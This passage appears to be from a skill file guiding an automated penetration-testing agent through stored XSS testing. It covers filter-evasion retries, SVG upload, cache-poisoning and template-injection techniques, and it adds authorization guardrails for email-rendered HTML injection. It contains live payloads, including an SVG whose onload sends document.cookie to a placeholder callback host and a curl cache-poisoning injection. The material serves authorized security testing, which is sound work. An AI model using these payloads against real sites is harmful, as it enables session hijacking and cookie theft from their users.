- `inconclusive`: Payload encoded in all tested fields; WAF strips all variants; API returns JSON that client renders via textContent (safe).
- `blocked`: Admin-view context requires OOB; OOB not authorized yet; second-account viewer not available.

### Retry Strategy

Change encoding, context marker and storage location:
- If `<script>` is blocked: try `<img onerror>`, `<svg onload>`, `<body onload>`
- If angle brackets are encoded: try attribute injection `">` or JavaScript context `';`
- If HTML encoding is server-side: check if client-side rendering (SPA) re-renders the stored JSON without encoding
- If UTF-8 encoding is applied: try Unicode escape sequences `<script>`

#### reddelexc Techniques (2.1.0)

##### SVG Upload → Stored XSS
SVG is XML that browsers parse and execute:
```xml
<!-- uploaded_payload.svg -->
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://CALLBACK.oast.fun/svgxss?c='+document.cookie)">
  <rect width="100" height="100"/>
</svg>
```
1. Upload as profile picture/attachment where SVG is accepted.
2. Confirm the browser serves SVG with `Content-Type: image/svg+xml` (not `text/plain`).
3. Visit the direct SVG URL — execution confirms stored XSS.

##### Web Cache Poisoning → Stored XSS (data.gov $X)
```
1. Find a cached page that reflects a user-controlled header (X-Forwarded-Host, X-Original-URL).
2. Inject XSS payload via the unkeyed header.
3. If cached → all subsequent visitors execute your XSS payload.
```
```bash
curl -sS 'https://target.com/popular-page'   -H 'X-Forwarded-Host: "><script>alert(1)</script>'
### Check if Age: header > 0 in response → cached
```

##### Template Injection → XSS Chain (GitLab Kroki $13.9k)
Server-Side Template Injection that renders to HTML output creates stored XSS:
```
1. Find a template rendering endpoint (email templates, report builders, markdown renderers).
2. Inject SSTI payload that produces XSS payload in rendered HTML.
3. Mermaid/Kroki diagram injection: embed JS payload in diagram source.
```

### Chaining Opportunities

- Stored XSS in admin panel → all admin session tokens at risk → mass ATO.
- Stored XSS + CSRF token theft → bypass CSRF protection for any sensitive action.
- Stored XSS + OAuth implicit flow → steal OAuth access tokens from victims.
- Blind stored XSS + admin OOB confirmation → critical severity upgrade.
- Self-XSS + clickjacking → turn self-XSS into multi-user attack.

### False Positive Controls

- Confirm persistence after reload (retrieve twice, different session).
- Confirm payload appears in another authorized viewer context (not just the submitter's own view).
- Distinguish HTML encoding (`&lt;`) from raw tags (`<`).
- Confirm the context is executable — `<div>` containing tag text vs. tag actually interpreted as HTML.

### Post-Execution Updates

Update offensive_state, cross_phase_memory, hypothesis_engine, attack_path_engine and phase_ledger.

### Extension: HTML Injection Rendered in an Email Client, Not a Browser DOM

Support-ticket/contact-form fields are frequently interpolated unescaped into
an **internal notification email** rather than (or in addition to) a web
page — the "blind stored XSS in support ticket" pattern above assumes the
rendering surface is eventually a browser DOM an attacker's `<script>` can
run in. An email client is a materially different rendering surface and
needs its own confirmation methodology and impact framing:

1. **Do not assume script execution.** Most email clients strip or refuse to
   execute `<script>` and block remote content by default — the realistic,
   provable impact class here is **phishing/spoofing** (an injected `<a
   href>` styled to look like a legitimate internal link) and **tracking
   pixels** (`<img src>` that fires when the recipient opens the email),
   not cookie theft or session hijack. Frame findings accordingly — do not
   report "stored XSS" impact language for an email-only sink unless the
   HTML also happens to render somewhere in-app too (check both).
2. **Confirmation requires an OOB beacon, not a retrieval request** — unlike
   the browser-DOM workflow (submit, then GET the page yourself as a viewer
   account), you generally have no API to "read back" the internal email as
   it was rendered by the recipient's mail client. Use `interactsh` (or
   equivalent OOB) as the `<img src>` target and treat an inbound HTTP
   request as confirmation the email was opened and the tag rendered —
   authorized OOB only, exactly as the blind-XSS section above requires.
3. **Check the DTO/validation layer, not just the render**: a field with no
   `@MaxLength` and no charset filter is worth flagging on its own even
   before execution is confirmed — it signals the same missing-escaping
   root cause and also enables oversized-payload abuse.
4. Submitting this payload has a real, non-reversible side effect (a genuine
   email is generated and delivered to a real internal inbox/team) — treat
   it like the destructive-payload guardrail even though the payload itself
   is benign: confirm explicit authorization for *this specific* endpoint
   before firing it, separately from generic scope authorization.

#### Extension Changelog

- 2026-08-05: Added after a live re-validation identified a support-ticket
  endpoint that interpolates `reason`/`resource`/`content` unescaped into an
  internal support email template — the existing workflow's "blind stored
  XSS via support ticket" pattern didn't yet distinguish an email-client
  rendering surface from a browser DOM one, which changes both the
  confirmation method (OOB beacon vs. retrieval request) and the honest
  impact framing (phishing/tracking vs. script execution).

#### Changelog

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: SVG upload XSS with fetch cookie exfil, web cache poisoning → stored XSS, template injection → XSS chain from reddelexc TOPXSS.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Two-step submit+retrieve methodology, HTML encoding detection (raw vs &lt;), context-aware payload selection, OOB blind XSS for admin panels, file upload filename XSS, two-account viewer/submitter pattern, severity classification, negative control for encoding confirmation.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: manual-seed-xss-001
- Change type: initial_skill
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
